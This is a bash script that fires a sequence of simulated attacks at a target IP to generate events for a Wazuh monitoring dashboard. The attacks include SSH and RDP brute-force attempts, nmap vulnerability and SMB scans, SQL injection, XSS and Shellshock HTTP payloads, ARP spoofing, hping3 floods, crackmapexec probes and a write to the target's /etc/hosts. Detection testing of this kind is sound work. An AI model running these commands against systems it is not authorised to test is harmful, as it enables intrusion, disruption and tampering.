#!/bin/bash

TARGET="$1"

if [[ -z "$TARGET" ]]; then
    echo "Usage: $0 <target-ip>"
    exit 1
fi

echo "Running REAL event generation against $TARGET ..."
sleep 1

###############################################
# 1. SSH brute-force simulation
###############################################
echo "[*] Triggering SSH brute failures..."
for i in {1..5}; do
    timeout 3 ssh -o ConnectTimeout=1 -o StrictHostKeyChecking=no \
        -o PreferredAuthentications=password \
        -o PubkeyAuthentication=no \
        bogususer@"$TARGET" "exit" 2>/dev/null
done

###############################################
# 2. Nmap scans (multiple real IDS triggers)
###############################################
echo "[*] Running Nmap scans..."

timeout 20 nmap -sS -Pn -T4 "$TARGET" >/dev/null 2>&1
timeout 20 nmap -sV -Pn -T4 "$TARGET" >/dev/null 2>&1
timeout 20 nmap -sU -Pn -T4 --top-ports 50 "$TARGET" >/dev/null 2>&1
timeout 20 nmap --script vuln "$TARGET" >/dev/null 2>&1
timeout 20 nmap --script smb-enum-users.nse -p445 "$TARGET" >/dev/null 2>&1
timeout 20 nmap --scanflags SYNFINURG -p80 "$TARGET" >/dev/null 2>&1

###############################################
# 3. HTTP malicious requests (web attacks)
###############################################
echo "[*] Triggering HTTP attack requests..."
curl -s "http://$TARGET/?id=1%20UNION%20SELECT%20password%20FROM%20users" >/dev/null
curl -s "http://$TARGET/?q=<script>alert(1)</script>" >/dev/null
curl -s -A "() { :;}; /bin/bash -c 'id'" "http://$TARGET/cgi-bin/test" >/dev/null
curl -s "http://$TARGET/login.php?user=admin'--" >/dev/null
curl -s -X POST -d "username=admin&password=wrong" "http://$TARGET/login" >/dev/null

###############################################
# 4. ICMP Ping spike
###############################################
echo "[*] Sending ICMP spike..."
ping -c 20 -i 0.05 "$TARGET" >/dev/null 2>&1

###############################################
# 5. SMB / NetBIOS scans
###############################################
echo "[*] Triggering SMB probes..."
timeout 10 nmap --script smb-os-discovery.nse -p445 "$TARGET" >/dev/null 2>&1
smbclient -U "fakeuser%fakepass" -L //$TARGET -m SMB3 -t 3 2>/dev/null

###############################################
# 6. DNS flood-lite
###############################################
echo "[*] Sending DNS queries..."
for i in {1..30}; do
    timeout 2 dig @$TARGET google.com >/dev/null 2>&1
done

###############################################
# 7. RDP brute-force if open
###############################################
if timeout 5 nmap -p 3389 "$TARGET" | grep -q "open"; then
    echo "[*] RDP open — invalid login probes..."
    for i in {1..3}; do
        timeout 5 xfreerdp +auth-only /u:wrong /p:wrong /v:$TARGET >/dev/null 2>&1
    done
fi

###############################################
# 8. ARP spoof attempt (IDS trigger)
###############################################
echo "[*] Performing ARP spoof (brief)..."
if command -v arpspoof >/dev/null 2>&1; then
    arpspoof -t "$TARGET" 192.168.1.1 >/dev/null 2>&1 &
    sleep 3
    kill $!
fi

###############################################
# 9. DHCP starvation noise
###############################################
echo "[*] Sending DHCP noise..."
for i in {1..5}; do
    timeout 3 dhclient -1 -t 1 -sf /bin/true -d -nw -v 2>/dev/null
done

###############################################
# 10. Firewall hammer (Netcat + Hping)
###############################################
echo "[*] Triggering firewall logs..."
nc -zv "$TARGET" 1-1024 >/dev/null 2>&1
timeout 5 hping3 -S -p 80 -c 50 "$TARGET" >/dev/null 2>&1

###############################################
# 11. File Integrity Monitoring triggers (Linux SSH only)
###############################################
echo "[*] FIM triggers..."
timeout 3 ssh "$TARGET" "touch /tmp/wazuh-test" 2>/dev/null
timeout 3 ssh "$TARGET" "echo test >> /etc/hosts" 2>/dev/null
timeout 3 ssh "$TARGET" "rm -f /tmp/wazuh-test" 2>/dev/null

###############################################
# 12. PowerShell attack simulation (Windows)
###############################################
echo "[*] Windows PowerShell simulation (if WinRM open)..."
if timeout 5 nmap -p 5985 "$TARGET" | grep -q "open"; then
    winrm_command="powershell -Command \"Get-LocalUser; whoami /priv\""
    timeout 5 crackmapexec winrm $TARGET -u fake -p fake -X "$winrm_command" >/dev/null 2>&1
fi

###############################################
# 13. WMI probes (Windows)
###############################################
echo "[*] WMI probes..."
timeout 5 crackmapexec smb $TARGET --users --shares --sessions >/dev/null 2>&1

###############################################
# 14. CMS brute-force (WordPress/Joomla)
###############################################
echo "[*] CMS brute attempts..."
curl -s -X POST -d "log=admin&pwd=wrong123" "http://$TARGET/wp-login.php" >/dev/null
curl -s -X POST -d "username=admin&password=wrong" "http://$TARGET/administrator/index.php" >/dev/null

###############################################
# 15. Weird TCP flag tests
###############################################
echo "[*] Strange TCP flag packets..."
timeout 5 hping3 -F -S -R -P -U -Y -X -c 20 "$TARGET" >/dev/null 2>&1

###############################################
# COMPLETED
###############################################
echo "[✓] Completed. Check your Wazuh dashboard for REAL events."

